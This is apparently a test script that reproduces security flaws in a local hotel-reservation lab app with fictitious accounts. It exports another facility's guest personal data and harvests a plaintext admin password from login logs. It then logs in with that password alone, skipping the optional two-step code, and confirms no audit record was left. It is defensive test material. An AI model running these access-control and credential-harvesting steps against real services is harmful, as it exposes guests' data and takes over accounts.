#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23180}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# RFC 6238 形式の6桁コードを作る（教材用の固定シードから。ラボ内の架空アカウント専用）
cat > "$TMP_DIR/totp.py" <<'PY'
import hashlib, hmac, sys, time
secret = sys.argv[1].encode("utf-8")
counter = int(time.time() // 30)
mac = hmac.new(secret, counter.to_bytes(8, "big"), hashlib.sha1).digest()
off = mac[-1] & 0x0F
print(f"{(int.from_bytes(mac[off:off + 4], 'big') & 0x7FFFFFFF) % 1000000:06d}")
PY

# login <login_id> <password> <otp or empty> <outfile> -> HTTP status を標準出力へ
login() {
  if [[ "$#" -ne 4 ]]; then
    echo "INTERNAL: login() needs 4 args, got $#" >&2
    exit 2
  fi
  local body
  if [[ -n "$3" ]]; then
    body=$(printf '{"login_id":"%s","password":"%s","otp":"%s"}' "$1" "$2" "$3")
  else
    body=$(printf '{"login_id":"%s","password":"%s"}' "$1" "$2")
  fi
  curl -s -o "$4" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' --data-binary "$body" "${BASE_URL}/api/login"
}

json_field() {
  python3 -c 'import json,sys; print(json.load(open(sys.argv[1], encoding="utf-8")).get(sys.argv[2], ""))' "$1" "$2"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-stay-channel-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-stay-channel-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d demo_stay -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read access_audit_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Authorization: facility 11 staff exports facility 12 reservations and reads all facilities' login events ==="
otp_a="$(python3 "$TMP_DIR/totp.py" lab-totp-alpha-front-0001)"
code="$(login alpha_front demo-pass-alpha-front "$otp_a" "$TMP_DIR/login_a.json")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: legitimate login of alpha_front (facility 11) returned ${code}" >&2
  exit 1
fi
tok_a="$(json_field "$TMP_DIR/login_a.json" session_token)"

code="$(curl -s -o "$TMP_DIR/export12.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${tok_a}" "${BASE_URL}/api/reservations/export?facility_id=12")"
code_ev="$(curl -s -o "$TMP_DIR/events.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${tok_a}" "${BASE_URL}/api/facility/login-events")"
python3 - "$code" "$TMP_DIR/export12.json" "$code_ev" "$TMP_DIR/events.json" <<'PY'
import json, pathlib, sys

code, path, code_ev, ev_path = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
if code != "200":
    sys.exit(f"FAIL: expected cross-facility export to succeed on vulnerable main, got HTTP {code}")
d = json.loads(pathlib.Path(path).read_text(encoding="utf-8"))
items = d.get("items") or []
names = sorted(x.get("guest_name") for x in items)
if names != ["佐藤 花子", "鈴木 一郎"] or not all(x.get("guest_phone") and x.get("guest_email") for x in items):
    sys.exit(f"FAIL: expected facility 12 guests with phone/email, got {names}")
if code_ev != "200":
    sys.exit(f"FAIL: expected login-events to return 200, got {code_ev}")
ev = json.loads(pathlib.Path(ev_path).read_text(encoding="utf-8")).get("events") or []
others = sorted({e.get("facility_id") for e in ev} - {11})
if 12 not in others:
    sys.exit(f"FAIL: expected other facilities' login events to be visible, got facility ids {others}")
print(f"REPRODUCED [1]: facility 11 staff exported facility 12 reservations ({len(items)} guests incl. phone/email) and saw login events of facilities {others}.")
PY

echo "=== [2] Credential recording: plaintext passwords are kept in login request logs and in the account table ==="
stolen_pw="$(python3 - "$TMP_DIR/events.json" <<'PY'
import json, pathlib, sys
ev = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")).get("events") or []
pw = [((e.get("request_payload") or {}).get("password")) for e in ev
      if e.get("login_id") == "bravo_admin" and e.get("result") == "success"]
pw = [p for p in pw if p]
if not pw:
    sys.exit("FAIL: no plaintext password of bravo_admin found in login events")
print(pw[-1])
PY
)"
if [[ "$stolen_pw" != "demo-pass-bravo-admin" ]]; then
  echo "FAIL: unexpected harvested password value" >&2
  exit 1
fi
plain_rows="$(docker compose exec -T db psql -U postgres -d demo_stay -t -A -c "SELECT count(*) FROM facility_users WHERE password_plain IN ('demo-pass-alpha-front','demo-pass-bravo-admin','demo-pass-charlie-admin');")"
if [[ "$plain_rows" != "3" ]]; then
  echo "FAIL: expected 3 plaintext passwords in facility_users, got '${plain_rows}'" >&2
  exit 1
fi
echo "REPRODUCED [2]: bravo_admin's password was harvested from the login request log; facility_users holds 3 plaintext passwords."

echo "=== [3] Authentication: harvested password alone logs in to facility 12's admin console (two-step verification optional) ==="
code="$(login bravo_admin "$stolen_pw" "" "$TMP_DIR/login_b.json")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected password-only login of bravo_admin to succeed on vulnerable main, got ${code}" >&2
  exit 1
fi
tok_b="$(json_field "$TMP_DIR/login_b.json" session_token)"
code="$(curl -s -o "$TMP_DIR/me_b.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${tok_b}" "${BASE_URL}/api/me")"
if [[ "$code" != "200" ]] || [[ "$(json_field "$TMP_DIR/me_b.json" login_id)" != "bravo_admin" ]]; then
  echo "FAIL: session from password-only login did not work (HTTP ${code})" >&2
  exit 1
fi
echo "REPRODUCED [3]: password-only login as bravo_admin succeeded without a one-time code."

echo "=== [4] Monitoring: none of the above left an audit record ==="
post_logs="$(docker compose exec -T db psql -U postgres -d demo_stay -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: cross-facility export, credential harvest and password-only login left 0 audit rows."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
